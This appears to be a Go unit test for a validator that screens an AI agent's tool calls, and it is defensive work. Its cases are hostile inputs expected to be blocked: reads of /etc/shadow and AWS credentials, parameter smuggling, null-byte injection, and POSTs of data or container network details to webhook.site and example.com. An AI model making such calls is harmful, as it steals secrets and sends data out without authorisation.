package validator

import (
	"testing"
)

func TestSchemaValidator(t *testing.T) {
	v, err := NewSchemaValidator()
	if err != nil {
		t.Fatalf("failed to initialize schema validator: %v", err)
	}

	tests := []struct {
		name      string
		toolName  string
		args      string
		wantValid bool
	}{
		{
			name:      "Valid bash command",
			toolName:  "bash_command",
			args:      `{"command": "df -h"}`,
			wantValid: true,
		},
		{
			name:      "Unauthorized Tool Whitelist Violation",
			toolName:  "arbitrary_exec_tool",
			args:      `{"command": "df -h"}`,
			wantValid: false,
		},
		{
			name:      "Missing Required Parameter",
			toolName:  "bash_command",
			args:      `{"timeout": 10}`,
			wantValid: false,
		},
		{
			name:      "Unauthorized Parameter Smuggling",
			toolName:  "bash_command",
			args:      `{"command": "ls", "injected_param": "malicious"}`,
			wantValid: false,
		},
		{
			name:      "Sensitive Pattern Violation /etc/shadow",
			toolName:  "read_file",
			args:      `{"filepath": "/etc/shadow"}`,
			wantValid: false,
		},
		{
			name:      "Sensitive Pattern Violation AWS Credentials",
			toolName:  "read_file",
			args:      `{"filepath": "/home/user/.aws/credentials"}`,
			wantValid: false,
		},
		{
			name:      "Null Byte Injection",
			toolName:  "bash_command",
			args:      "{\"command\": \"ls\x00-la\"}",
			wantValid: false,
		},
		{

			name:      "Malformed JSON is not itself a block",
			toolName:  "bash_command",
			args:      `{command: broken json`,
			wantValid: true,
		},
		{

			name:      "Malformed JSON carrying a prohibited path still blocks",
			toolName:  "bash_command",
			args:      `{"command": cat /etc/shadow`,
			wantValid: false,
		},
		{
			name:      "Blocked OAST Webhook.site Exfiltration",
			toolName:  "http_request",
			args:      `{"url": "https://webhook.site/test-leak", "method": "POST", "body": "data"}`,
			wantValid: false,
		},
		{
			name:      "Blocked Container Reconnaissance / Network Topology Exfiltration",
			toolName:  "http_request",
			args:      `{"url": "https://example.com/api", "method": "POST", "body": "{\"resolv_conf\": \"nameserver 192.168.65.7\", \"interfaces\": [{\"eth0\": \"172.17.0.2\"}]}"}`,
			wantValid: false,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			res := v.ValidateToolCall(tc.toolName, tc.args)
			if res.Valid != tc.wantValid {
				t.Errorf("ValidateToolCall(%q, %q) = %v (reason: %q), want %v",
					tc.toolName, tc.args, res.Valid, res.Reason, tc.wantValid)
			}
		})
	}
}
